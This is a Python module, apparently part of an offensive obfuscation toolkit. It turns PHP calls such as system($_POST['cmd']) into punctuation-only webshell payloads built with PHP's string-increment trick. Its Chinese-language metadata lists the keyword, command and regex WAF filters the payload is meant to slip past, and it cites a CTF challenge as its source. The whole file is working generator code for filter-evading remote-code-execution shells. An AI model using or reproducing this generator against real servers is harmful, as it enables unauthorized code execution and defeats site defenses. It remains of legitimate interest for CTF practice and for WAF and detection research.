"""PHP no-alphanumeric self-increment webshell generator.

Input is a complete PHP call fragment such as ``assert($_POST['_'])`` or
``system($_POST['cmd'])``.  The output is a payload fragment built only from
punctuation and underscores: PHP's alphanumeric string increment constructs
the uppercase callable name, the superglobal name, and the array key.  The
payload contains no ASCII letters or digits of its own.

Reference scheme: NSSCTF note 8577 / SWPUCTF 2021 hardrce_3.  This module only
builds text.  It never executes PHP, starts processes, or accesses the network.
"""

from __future__ import annotations

import re

from ..constants import PHP_INCREMENT_CATEGORY
from .base import ObfuscationError, Obfuscator
from .helpers import ALL_SHELLS

# func($_POST['key']) / func($_GET["key"]) etc.  Only a complete single call is
# accepted; trailing semicolon and surrounding whitespace are optional.
PHP_CALL_RE = re.compile(
    r"^\s*@?\s*\\?(?P<func>[A-Za-z_][A-Za-z0-9_]*)\s*"
    r"\(\s*\$(?P<global>_(?:POST|GET|REQUEST|COOKIE))\s*"
    r"\[\s*(?P<quote>['\"])(?P<key>[A-Za-z0-9_]+)(?P=quote)\s*\]\s*\)"
    r"\s*;?\s*$"
)

SUPPORTED_GLOBALS = ("_POST", "_GET", "_REQUEST", "_COOKIE")

# PHP language constructs are not callable through a variable function.  eval
# is special-cased to ASSERT because on PHP 7 assert("code") evaluates code and
# is the only useful way to express the referenced eval-style shell without
# literal letters; PHP 8 no longer evaluates string assertions.
PHP_NON_CALLABLE = {
    "die", "exit", "echo", "print", "include", "include_once", "require",
    "require_once", "isset", "empty", "unset", "list", "array", "return",
    "yield", "match", "clone", "new", "throw", "goto", "break", "continue",
    "declare", "global", "static", "function", "class", "interface", "trait",
    "enum", "namespace", "use", "as", "and", "or", "xor", "instanceof",
    "insteadof", "if", "else", "elseif", "while", "do", "for", "foreach",
    "switch", "case", "default", "try", "catch", "finally", "fn",
}

# Variables consist only of "$" and underscores, so the payload needs no
# literal letters for its own plumbing.
_ARRAY_VAR = "$_"          # initially "Array" (array-to-string), finally superglobal array
_UPPER_BASE = "$__"        # "A"
_LOWER_BASE = "$___"       # "a"
_SCRATCH = "$____"         # one incremented character
_FUNC_VAR = "$_____"       # generated callable name (uppercase)
_GLOBAL_VAR = "$______"    # generated superglobal name, e.g. _POST
_KEY_VAR = "$_______"      # generated parameter key, preserving case
_ONE = "(![])"             # true; true + true ... produces integers without digits


def _digit_expression(digit: int) -> str:
    """Return a no-digit PHP expression whose string value is ``digit``."""
    if digit == 1:
        return _ONE
    if digit == 0:
        return f"({_ONE}-{_ONE})"
    return "(" + "+".join([_ONE] * digit) + ")"


def parse_php_call(fragment: str) -> tuple[str, str, str]:
    """Parse ``func($_POST['key'])`` into (callable, superglobal, key).

    The callable is uppercased because PHP function names are case-insensitive;
    ``eval`` maps to ``ASSERT`` (PHP 7 string-assert semantics).  The
    superglobal is returned with its leading underscore, e.g. ``_POST``.
    """
    match = PHP_CALL_RE.fullmatch(fragment)
    if match is None:
        raise ObfuscationError(
            "PHP 自增马需要完整调用片段，例如 "
            "assert($_POST['_']) 或 system($_POST['cmd'])；"
            "支持 $_POST、$_GET、$_REQUEST、$_COOKIE，键名仅限 ASCII 字母、数字、下划线。"
        )
    func = match.group("func")
    lower = func.lower()
    if lower in PHP_NON_CALLABLE:
        raise ObfuscationError(
            f"“{func}”是 PHP 语言结构或非可调用名称，不能作为变量函数调用；"
            "请使用 assert、system、print_r 等可调用函数。"
        )
    target = "ASSERT" if lower == "eval" else func.upper()
    return target, match.group("global"), match.group("key")


class _PayloadBuilder:
    def __init__(self) -> None:
        self.statements: list[str] = []
        self._scratch_char: str | None = None

    def add(self, statement: str) -> None:
        self.statements.append(statement)

    def append_letter(self, target: str, char: str) -> None:
        if self._scratch_char == char:
            self.add(f"{target}.={_SCRATCH}")
            return
        upper = "A" <= char <= "Z"
        base = _UPPER_BASE if upper else _LOWER_BASE
        offset = ord(char) - (ord("A") if upper else ord("a"))
        self.add(f"{_SCRATCH}={base}")
        if offset:
            self.statements.extend(f"{_SCRATCH}++" for _ in range(offset))
        self.add(f"{target}.={_SCRATCH}")
        self._scratch_char = char

    def append_string(self, target: str, text: str) -> None:
        self.add(f"{target}=''")
        for char in text:
            if ("A" <= char <= "Z") or ("a" <= char <= "z"):
                self.append_letter(target, char)
            elif char == "_":
                self.add(f"{target}.='_'")
            elif "0" <= char <= "9":
                self.add(f"{target}.={_digit_expression(int(char))}")
            else:  # pragma: no cover - guarded by the parser
                raise ObfuscationError(f"无法用自增构造字符 {char!r}")

    def finish(self) -> str:
        return ";".join(self.statements) + ";"


def generate_php_increment_payload(fragment: str) -> str:
    """Generate a no-alphanumeric self-increment payload for a PHP call."""
    func, superglobal, key = parse_php_call(fragment)
    builder = _PayloadBuilder()
    # $_ becomes "Array"; offsets 0 and 3 are "A" and "a".  Integer offsets are
    # generated from boolean arithmetic so no digits appear in the payload.
    builder.add("$_=[]")
    builder.add('$_=@"$_"')
    builder.add(f"{_UPPER_BASE}={_ARRAY_VAR}[{_digit_expression(0)}]")
    builder.add(f"{_LOWER_BASE}={_ARRAY_VAR}[{_digit_expression(3)}]")
    builder.append_string(_FUNC_VAR, func)
    builder.append_string(_GLOBAL_VAR, superglobal)
    builder.append_string(_KEY_VAR, key)
    builder.add(f"{_ARRAY_VAR}=$${_GLOBAL_VAR[1:]}")
    builder.add(f"{_FUNC_VAR}({_ARRAY_VAR}[{_KEY_VAR}])")
    return builder.finish()


class PhpIncrementShell(Obfuscator):
    id = "php_increment"
    name = "PHP 无字母数字自增马"
    category = PHP_INCREMENT_CATEGORY
    description = (
        "输入完整 PHP 调用片段（如 assert($_POST['_'])、system($_POST['cmd'])），"
        "自动解析函数名、超全局与参数键，生成完全不含 ASCII 字母/数字的自增构造 payload；"
        "eval 映射为 PHP 7 语义的 ASSERT。"
    )
    principle = (
        "把数组转成字符串 \"Array\"，取首字母 A/a 作种子；"
        "用字符串自增 $__++ 和 .= 构造函数名、超全局名与键，再用变量变量取得超全局并调用。"
    )
    example = generate_php_increment_payload("assert($_POST['_'])")
    shell_compatibility = ALL_SHELLS
    applicable_when = [
        "keyword_blacklist", "command_blacklist", "path_blacklist", "regex_waf",
        "http_body_filtered", "digits_filtered", "uppercase_filtered",
        "lowercase_filtered", "space_filtered",
    ]
    avoid_when = [
        "single_quote_filtered", "double_quote_filtered", "quotes_filtered",
        "semicolon_filtered", "dollar_filtered", "dot_filtered",
    ]
    requires = ["php"]
    risk_note = (
        "输出是 PHP 代码片段，不是 Bash 命令，也不含 <?php 标签；与 Shell 选择无关。"
        "payload 不含 ASCII 字母/数字，但仍含单引号、双引号、分号、$、.，并依赖可调用函数；"
        "eval 会改生成 ASSERT——PHP 7 下 assert 字符串可执行代码，PHP 8 不再执行字符串断言。"
    )

    def obfuscate(self, command: str) -> str:
        return generate_php_increment_payload(command)
